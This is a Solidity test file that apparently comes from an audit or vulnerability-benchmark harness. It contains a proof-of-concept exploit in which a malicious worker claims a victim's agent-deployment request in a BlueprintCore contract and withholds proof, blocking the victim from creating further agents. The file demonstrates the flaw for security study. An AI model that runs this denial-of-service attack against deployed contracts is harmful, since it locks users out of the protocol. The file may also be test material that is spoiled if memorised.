// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_509_L03_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF01);
    address internal constant WORKER = address(0xCAFE01);
    uint256 internal constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _data(bytes32 pid, string memory prop) private view returns (bytes memory) {
        return abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (pid, prop, address(0), "https://server", address(mockToken))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(WORKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));

        // Probe 1: legitimate agent creation succeeds before the attack
        vm.prank(VICTIM);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), _data(pid1, "proposal1"));
        assertTrue(okBefore, "setup probe failed");
        bytes32 reqId1 = blueprint.getLatestDeploymentRequestID(VICTIM);

        // Attack: malicious worker picks up the request and withholds proof
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid1, reqId1);

        // Probe 2: a fresh legitimate agent creation must now revert if DoS exists
        vm.prank(VICTIM);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), _data(pid2, "proposal2"));
        assertFalse(okAfter, "DoS not demonstrated: fresh agent creation still succeeds");
    }
}
